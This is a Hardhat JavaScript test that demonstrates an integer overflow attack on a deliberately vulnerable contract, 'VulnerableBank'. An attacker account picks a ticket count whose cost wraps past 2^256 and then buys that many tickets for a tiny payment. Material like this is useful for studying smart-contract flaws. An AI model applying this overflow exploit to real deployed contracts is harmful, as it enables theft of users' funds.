const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Integer overflow attack on VulnerableBank", function () {
  it("buys a huge number of tickets for almost nothing", async function () {
    const [owner, attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();

    const TICKET_PRICE = ethers.parseEther("1"); // 10^18
    const TWO_256 = 2n ** 256n;

    // Smallest count where count * TICKET_PRICE >= 2^256, so it wraps.
    // Using ceiling division to guarantee we cross the boundary.
    const count = (TWO_256 + TICKET_PRICE - 1n) / TICKET_PRICE;

    // What the wrapped "total" ends up being, computed the same way
    // Solidity's unchecked arithmetic would (mod 2^256).
    const wrappedTotal = (count * TICKET_PRICE) % TWO_256;

    console.log("Ticket count requested: ", count.toString());
    console.log("Wrapped total (wei):    ", wrappedTotal.toString());
    console.log("Wrapped total (ETH):    ", ethers.formatEther(wrappedTotal));

    // Pay only the wrapped (tiny) amount, not count * 1 ETH
    await bank.connect(attacker).buyTickets(count, { value: wrappedTotal });

    const tickets = await bank.tickets(attacker.address);
    console.log("Tickets owned by attacker:", tickets.toString());

    expect(tickets).to.equal(count);
  });
});